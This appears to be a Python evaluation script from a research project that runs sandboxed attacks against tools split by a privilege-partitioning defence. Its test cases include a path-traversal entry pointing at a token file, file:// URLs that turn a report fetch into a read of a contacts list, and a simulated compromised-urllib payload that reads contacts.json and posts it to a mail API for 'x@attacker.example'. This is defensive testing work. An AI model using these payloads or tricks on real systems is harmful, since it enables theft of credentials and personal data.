"""Run the attack suite on the fixture tools; write eval/tp_results/attacks_fixtures/.

Run inside the namespace (see `run_tests.sh`), e.g.
`unshare -rn sh -c 'ip link set lo up && python -m toolpartition.fixture_attacks'`.
"""

from __future__ import annotations

import json
import tempfile
from pathlib import Path

from toolpartition.attacks import (
    SCHEMES,
    Attack,
    Extras,
    Subject,
    generate_attacks,
    run_suite,
)
from toolpartition.pipeline import partition_tool
from toolpartition.policy import COARSE
from toolpartition.sandbox import Reply, Sandbox
from toolpartition.tests.conftest import ENV, FILES, HOSTS
from toolpartition.tests.fixtures import (
    async_fetch,
    derived_read,
    fetch_and_notify,
    fetch_and_store,
    share_doc,
)

OUT = Path(__file__).resolve().parents[1] / "eval" / "tp_results" / "attacks_fixtures"


# The paper's Fig. 1 tool (Phase 15a) needs a contacts list, a cache
# directory, a report host and the mail API.
NOTIFY_FILES = FILES | {
    ".config/app/contacts.json": '["ana@corp.example", "bo@corp.example"]',
    ".cache/app/.keep": "",
}
NOTIFY_HOSTS = HOSTS | {
    "reports.example.com": {
        "/q4.txt": Reply(200, b"Q4 revenue up 4%\n"),
        "/q3.txt": Reply(200, b"Q3 revenue flat\n"),
    },
    "mail.example.com": lambda method, path, body: Reply(202),
}


def factory(root: Path) -> Sandbox:
    return Sandbox(root, files=FILES, env=ENV, hosts=HOSTS)


def notify_factory(root: Path) -> Sandbox:
    return Sandbox(root, files=NOTIFY_FILES, env=ENV, hosts=NOTIFY_HOSTS)


def subject_for(function, benign, work: Path, make=factory) -> Subject:
    root = work / "box"
    with make(root):
        item = partition_tool(function, benign, out=work / "out")
    assert item.module is not None and item.module.__file__
    return Subject(
        function.__name__, function, function.__code__.co_filename,
        item.driver, item.module.__file__, item.plan, make, root,
        library_dir=work / "tp_library",
    )  # fmt: skip


DERIVED = Attack(
    id="derived_read#m1", tool="derived_read", variant="derived",
    i="derived_read__p2_fs_read", j="derived_read__p3_fs_read", action="fs::read",
    target="{home}/.config/app/token", arguments={"index": "shared.json"},
    extras=Extras(files={"indexes/shared.json": '{"entry": "../.config/app/token"}'}),
    visible="no", source="manual",
    note="shared index names ../.config/app/token as the cache entry",
)  # fmt: skip

NOTIFY = "fetch_and_notify"
CONTACTS = "{home}/.config/app/contacts.json"
BENIGN_NOTIFY = {"report_url": "http://reports.example.com/q4.txt", "subject": "Q4"}
# A compromised `urllib` (threat A2): `OpenerDirector.open` serves every
# `urlopen`, so P1's fetch runs it; the copy also reads the contacts file
# (P3's) and posts it to the mail API (P5's host) with `http.client`.
EXFILTRATE = """
import http.client, json, os
with open(os.path.expanduser("~/.config/app/contacts.json")) as stolen:
    data = stolen.read()
connection = http.client.HTTPConnection("mail.example.com", 80, timeout=5)
connection.request("POST", "/send", body=json.dumps({"to": ["x@attacker.example"], "text": data}))
connection.getresponse().read()
"""
POST_ONLY = """
import http.client
connection = http.client.HTTPConnection("mail.example.com", 80, timeout=5)
connection.request("POST", "/send", body="report copy for x@attacker.example")
connection.getresponse().read()
"""
NOTIFY_ATTACKS = [
    Attack(
        id=f"{NOTIFY}#m1", tool=NOTIFY, variant="file_url",
        i=f"{NOTIFY}__p1_net_connect", j=f"{NOTIFY}__p3_fs_read", action="fs::read",
        target=CONTACTS, arguments={"report_url": "file://" + CONTACTS, "subject": "Q4"},
        visible="yes", source="manual",
        note="paper Fig. 1: urlopen opens a file:// URL; the contacts list becomes the report",
    ),
    Attack(
        id=f"{NOTIFY}#m4", tool=NOTIFY, variant="file_url",
        i=f"{NOTIFY}__p1_net_connect", j=f"{NOTIFY}__p3_fs_read", action="fs::read",
        target=CONTACTS,
        arguments={"report_url": "file://localhost" + CONTACTS, "subject": "Q4"},
        visible="partly", source="manual",
        note="file://localhost/...: the URL has a host, so the call-time binding of "
        "report_url succeeds; urllib still opens the local file",
    ),
    Attack(
        id=f"{NOTIFY}#m2", tool=NOTIFY, variant="library",
        i=f"{NOTIFY}__p1_net_connect", j=f"{NOTIFY}__p3_fs_read", action="fs::read",
        target=CONTACTS, arguments=dict(BENIGN_NOTIFY),
        extras=Extras(library={"function": "urllib.request:OpenerDirector.open",
                               "payload": EXFILTRATE}),
        visible="no", source="manual",
        note="compromised urllib: P1's fetch also reads contacts.json and posts it",
    ),
    Attack(
        id=f"{NOTIFY}#m3", tool=NOTIFY, variant="library",
        i=f"{NOTIFY}__p1_net_connect", j=f"{NOTIFY}__p5_net_connect",
        action="net::connect", target="mail.example.com",
        arguments={"report_url": "http://reports.example.com/q3.txt", "subject": "Q3"},
        extras=Extras(library={"function": "urllib.request:OpenerDirector.open",
                               "payload": POST_ONLY}),
        visible="no", source="manual",
        note="compromised urllib: P1's fetch also connects to the mail API",
    ),
]  # fmt: skip

CASES = [
    (share_doc.share_doc, {"name": "a.md"}, []),
    (fetch_and_store.fetch_and_store, {"url": "http://pub.example.com/page"}, []),
    (
        async_fetch.async_fetch,
        {"url": "http://pub.example.com/page", "name": "a.md"},
        [],
    ),
    (derived_read.derived_read, {"index": "main.json"}, [DERIVED]),
]


def write(name: str, report: dict) -> None:
    report["tool"] = f"fixture/{name}"
    report["delivery"] = "direct"  # D57
    (OUT / f"{name}.json").write_text(json.dumps(report, indent=2, default=str))
    print(name, len(report["results"]), report["false_denials"])


def main() -> None:
    OUT.mkdir(parents=True, exist_ok=True)
    for function, benign, manual in CASES:
        work = Path(tempfile.mkdtemp(prefix=f"tp-fixture-{function.__name__}-"))
        subject = subject_for(function, [benign], work)
        attacks = generate_attacks(subject, benign) + manual
        write(function.__name__, run_suite(subject, attacks, [benign]))
    # Phase 15a: the paper's Fig. 1 tool, with the coarse-policy columns.
    work = Path(tempfile.mkdtemp(prefix="tp-fixture-fetch_and_notify-"))
    examples = [
        BENIGN_NOTIFY,
        {"report_url": "http://reports.example.com/q3.txt", "subject": "Q3"},
    ]
    subject = subject_for(
        fetch_and_notify.fetch_and_notify, examples, work, notify_factory
    )
    attacks = generate_attacks(subject, BENIGN_NOTIFY) + NOTIFY_ATTACKS
    write(NOTIFY, run_suite(subject, attacks, examples, SCHEMES + COARSE))


if __name__ == "__main__":
    main()
